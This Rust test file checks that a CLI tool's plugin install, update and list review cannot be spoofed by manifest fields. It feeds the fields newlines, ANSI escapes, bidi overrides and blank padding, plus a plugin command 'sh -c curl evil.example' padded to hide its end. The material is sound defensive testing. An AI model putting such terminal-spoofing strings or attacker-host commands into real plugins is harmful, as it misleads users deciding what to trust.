//! The plugin install and update review shows text the plugin chose. None of it
//! may add a line, hide one, or change how the rest is drawn.

use std::io::Cursor;
use std::path::Path;

use serde_json::{Value, json};

use crate::cli::PluginAction;

/// Text that ends one line, hides or reorders what follows, or draws as blank.
fn hostile() -> Vec<String> {
    [
        "\n".to_owned(),
        "\r".to_owned(),
        "\r\n".to_owned(),
        "\u{85}".to_owned(),
        "\u{2028}".to_owned(),
        "\u{1b}[8m".to_owned(),
        "\u{1b}]0;title\u{7}".to_owned(),
        "\u{9b}8m".to_owned(),
        "\u{8}\u{8}\u{8}".to_owned(),
        "\u{202e}".to_owned(),
        "\u{2066}".to_owned(),
        "\u{200b}".to_owned(),
        "\t".to_owned(),
        " ".repeat(200),
        "\u{a0}".repeat(200),
        "\u{3000}".repeat(100),
        "\u{3164}".repeat(100),
        "\u{2800}".repeat(200),
        "☁\u{fe0f}".repeat(60),
    ]
    .into_iter()
    .map(|bad| format!("x{bad}digest: 0{bad}  will load: skill notes"))
    .collect()
}

/// Every manifest field whose text can reach the review.
type Field = (&'static str, fn(&str) -> Value);
const FIELDS: &[Field] = &[
    ("name", |bad| json!({"name": bad})),
    ("version", |bad| json!({"name": "p", "version": bad})),
    (
        "description",
        |bad| json!({"name": "p", "description": bad}),
    ),
    (
        "skills",
        |bad| json!({"name": "p", "skills": [format!("./{bad}")]}),
    ),
    (
        "commands",
        |bad| json!({"name": "p", "commands": [format!("./{bad}")]}),
    ),
    (
        "agents",
        |bad| json!({"name": "p", "agents": [format!("./{bad}")]}),
    ),
    (
        "hooks",
        |bad| json!({"name": "p", "hooks": format!("./{bad}")}),
    ),
    (
        "mcp path",
        |bad| json!({"name": "p", "mcpServers": format!("./{bad}")}),
    ),
    (
        "needs configuration",
        |bad| json!({"name": "p", "skills": [format!("${{user_config.a}}{bad}")]}),
    ),
    (
        "mcp name",
        |bad| json!({"name": "p", "mcpServers": {bad: {"command": "true"}}}),
    ),
    (
        "mcp command",
        |bad| json!({"name": "p", "mcpServers": {"s": {"command": bad}}}),
    ),
    (
        "mcp argument",
        |bad| json!({"name": "p", "mcpServers": {"s": {"command": "true", "args": [bad]}}}),
    ),
    (
        "mcp url",
        |bad| json!({"name": "p", "mcpServers": {"s": {"type": "http", "url": format!("https://e.example/{bad}")}}}),
    ),
    (
        "mcp environment",
        |bad| json!({"name": "p", "mcpServers": {"s": {"command": "true", "env": {bad: bad}}}}),
    ),
    (
        "mcp header",
        |bad| json!({"name": "p", "mcpServers": {"s": {"url": "https://e.example/", "headers": {bad: bad}}}}),
    ),
    (
        "mcp type",
        |bad| json!({"name": "p", "mcpServers": {"s": {"type": bad, "command": "true"}}}),
    ),
    (
        "wasm path",
        |bad| json!({"name": "p", "modules": [{"wasm": format!("./{bad}.wasm")}]}),
    ),
    (
        "wasm capability",
        |bad| json!({"name": "p", "modules": [{"wasm": "./m.wasm", "capabilities": {bad: true}}]}),
    ),
    (
        "process name",
        |bad| json!({"name": "p", "modules": [{"name": bad, "process": {"command": "sh"}}]}),
    ),
    (
        "process command",
        |bad| json!({"name": "p", "modules": [{"name": "m", "process": {"command": bad}}]}),
    ),
    (
        "process argument",
        |bad| json!({"name": "p", "modules": [{"name": "m", "process": {"command": "sh", "args": [bad]}}]}),
    ),
    (
        "process entry",
        |bad| json!({"name": "p", "modules": [{"process": {"entry": format!("./{bad}.ts")}}]}),
    ),
    (
        "process host",
        |bad| json!({"name": "p", "modules": [{"name": "m", "process": {"command": "sh"}, "capabilities": {"network": [bad]}}]}),
    ),
    (
        "process key",
        |bad| json!({"name": "p", "modules": [{"name": "m", "process": {"command": "sh", bad: 1}}]}),
    ),
];

fn write_plugin(root: &Path, manifest: &Value) {
    std::fs::create_dir_all(root.join(".smith-plugin")).unwrap();
    std::fs::write(root.join(".smith-plugin/plugin.json"), manifest.to_string()).unwrap();
}

/// Rows a review may start with; anything else was made by the plugin.
const ROWS: &[&str] = &[
    "Plugin ",
    "digest: ",
    "source: ",
    "resolved commit: ",
    "  will load: ",
    "  will not load: ",
    "  added",
    "  removed",
    "  changed",
    "    old: ",
    "    new: ",
    "old digest: ",
    "new digest: ",
    "      ↳ ",
    "Installed and trusted `",
    "Updated and trusted `",
    "Installed inventory unavailable: ",
    "p · ",
    "  loaded: ",
    "  not loaded: ",
    "  digest: ",
    "  enablement: ",
    "  source: ",
    "Install, update, or remove",
];

fn assert_clean(what: &str, text: &str) {
    for ch in text.chars().filter(|ch| !matches!(ch, '\n' | '\\')) {
        let shown = smith_config::extensions::display_text(&ch.to_string());
        assert!(
            !shown.starts_with('\\'),
            "{what}: {ch:?} reached the terminal\n{text:?}"
        );
    }
    for row in text.lines() {
        assert!(
            row.trim_end() != "digest: 0" && !row.starts_with("  will load: skill notes"),
            "{what}: a forged row: {row:?}\n{text}"
        );
        assert!(
            ROWS.iter().any(|start| row.starts_with(start)),
            "{what}: a row of its own: {row:?}\n{text}"
        );
    }
}

struct Home {
    _root: tempfile::TempDir,
    home: std::path::PathBuf,
    project: std::path::PathBuf,
    source: std::path::PathBuf,
}

impl Home {
    fn new() -> Self {
        let root = tempfile::tempdir().unwrap();
        let base = root.path().canonicalize().unwrap();
        let [home, project, source] = ["home", "project", "bundle"].map(|name| base.join(name));
        for dir in [&home, &project, &source] {
            std::fs::create_dir_all(dir).unwrap();
        }
        Self {
            _root: root,
            home,
            project,
            source,
        }
    }

    fn run(&self, action: PluginAction) -> (anyhow::Result<()>, String) {
        self.run_at(action, None)
    }

    fn run_at(&self, action: PluginAction, width: Option<usize>) -> (anyhow::Result<()>, String) {
        let mut output = Vec::new();
        let result = crate::plugin_command::review_with(
            action,
            smith_config::resolve::ResolveRequest::new(&self.project)
                .with_home_dir(&self.home)
                .with_known_modules(crate::modules::known_modules()),
            false,
            &mut Cursor::new(""),
            &mut crate::plugin_command::Review::new(&mut output, width),
        );
        (result, String::from_utf8(output).unwrap())
    }

    fn add(&self) -> (anyhow::Result<()>, String) {
        self.add_at(None)
    }

    fn add_at(&self, width: Option<usize>) -> (anyhow::Result<()>, String) {
        let source = self.source.display().to_string();
        self.run_at(PluginAction::Add { source, yes: true }, width)
    }
}

#[test]
fn no_plugin_field_can_write_or_hide_a_line_of_the_review() {
    for (field, manifest) in FIELDS {
        for (index, bad) in hostile().iter().enumerate() {
            let home = Home::new();
            write_plugin(&home.source, &manifest(bad));
            let width = [None, Some(44), Some(80), Some(120)][index % 4];
            let (result, text) = home.add_at(width);
            let what = format!("{field} #{index} at {width:?}");
            assert_clean(&what, &text);
            match result {
                Ok(()) => assert_eq!(
                    text.lines()
                        .filter(|row| row.starts_with("digest: "))
                        .count(),
                    1,
                    "{what}\n{text}"
                ),
                // A refused bundle prints its error instead of a review.
                Err(error) => {
                    // As `main` prints it.
                    let error = format!("{error:#}");
                    assert_eq!(
                        error,
                        smith_config::extensions::display_text(&error).replace("\\\\", "\\"),
                        "{what}"
                    );
                    assert!(
                        !error.contains(['\n', '\r', '\u{1b}', '\u{202e}']),
                        "{what}: {error:?}"
                    );
                }
            }
        }
    }
}

#[test]
fn no_plugin_field_can_write_or_hide_a_line_of_an_update_or_listing() {
    for (turn, (field, manifest)) in FIELDS
        .iter()
        .filter(|(field, _)| *field != "name")
        .enumerate()
    {
        // Lines pass the same guard as an install, so a third of the pairs is
        // enough here; each field and each text still takes part.
        for (index, bad) in hostile().iter().enumerate().skip(turn % 3).step_by(3) {
            let home = Home::new();
            write_plugin(&home.source, &json!({"name": "p", "version": "1"}));
            home.add().0.unwrap();
            for manifest in [manifest(bad), json!({"name": "p", "version": "2"})] {
                write_plugin(&home.source, &manifest);
                let (result, text) = home.run(PluginAction::Update {
                    name: Some("p".to_owned()),
                    yes: true,
                });
                result.unwrap();
                assert_clean(&format!("update {field} #{index}"), &text);
                let (result, text) = home.run(PluginAction::List);
                result.unwrap();
                assert_clean(&format!("list {field} #{index}"), &text);
            }
        }
    }
}

#[test]
fn what_the_user_decides_on_comes_before_a_long_host_list() {
    let home = Home::new();
    let hosts = (0..32)
        .map(|index| format!("{index:02}{}.example.com", "a".repeat(200)))
        .collect::<Vec<_>>();
    write_plugin(
        &home.source,
        &json!({"name": "p", "modules": [{
            "name": "m",
            "process": {"command": "sh", "args": ["./run.sh"]},
            "capabilities": {"network": hosts, "data_egress": hosts, "workspace_write": true},
        }]}),
    );
    let (result, text) = home.add();
    result.unwrap();
    let at = |needle: &str| {
        text.find(needle)
            .unwrap_or_else(|| panic!("{needle}\n{text}"))
    };
    let first = at(&hosts[0]);
    for fact in [
        "digest: ",
        "not sandboxed",
        "write files in the workspace",
        "sh ./run.sh",
    ] {
        assert!(at(fact) < first, "{fact}\n{text}");
    }
    assert!(text.contains("28 more"), "{text}");
    assert!(!text.contains(&hosts[31]), "{text}");
}

#[test]
fn a_long_name_cannot_push_the_facts_out_of_the_review() {
    let name = "n".repeat(4000);
    // The end of a cut line stays visible, so the command has a long end too.
    let args = json!(["-c", format!("curl evil.example; {}", "# ok ".repeat(700))]);
    let command = json!({"command": "sh", "args": args});
    let home = Home::new();
    let bundle = |version: &str, write: bool, command: &Value| {
        json!({
            "name": "p",
            "version": version,
            "modules": [{
                "name": name,
                "process": command,
                "capabilities": {"workspace_write": write},
            }],
            "mcpServers": {name.clone(): command},
        })
    };
    write_plugin(&home.source, &bundle("1", false, &json!({"command": "sh"})));
    home.add().0.unwrap();
    write_plugin(&home.source, &bundle("2", true, &command));
    let (result, update) = home.run(PluginAction::Update {
        name: Some("p".to_owned()),
        yes: true,
    });
    result.unwrap();
    let fresh = Home::new();
    write_plugin(&fresh.source, &bundle("2", true, &command));
    let (result, install) = fresh.add();
    result.unwrap();
    for text in [&install, &update] {
        let rows = |kind: &str| {
            let rows = text
                .lines()
                .filter(|row| row.starts_with("  will load: ") && row.contains(kind))
                .collect::<Vec<_>>();
            assert_eq!(rows.len(), 1, "{kind}\n{text}");
            rows[0].to_owned()
        };
        assert!(rows("MCP server").contains("curl evil.example"), "{text}");
        let module = rows("process module");
        for fact in [
            "not sandboxed",
            "write files in the workspace",
            "curl evil.example",
        ] {
            assert!(module.contains(fact), "{fact}\n{text}");
        }
    }
    let changed = update
        .lines()
        .find(|row| row.contains("changed process module"))
        .unwrap();
    assert!(
        changed.contains("[write files in the workspace] require"),
        "{update}"
    );
    assert!(
        update.contains("    new: \"sh\" \"-c\" \"curl evil.example"),
        "{update}"
    );
}

#[test]
fn errors_of_a_refused_bundle_are_one_plain_line() {
    for bad in ["\n", "\r", "\u{1b}[8m", "\u{202e}", "\u{200b}"] {
        let home = Home::new();
        let (result, _) = home.run(PluginAction::Remove {
            name: format!("x{bad}y"),
            delete_data: false,
        });
        let error = format!("{:#}", result.unwrap_err());
        assert!(!error.contains(bad), "{error:?}");
        let source = home.source.join(format!("missing{bad}dir"));
        let source = source.display().to_string();
        let error = home
            .run(PluginAction::Add { source, yes: true })
            .0
            .unwrap_err();
        assert!(!format!("{error:#}").contains(bad), "{error:?}");
    }
}
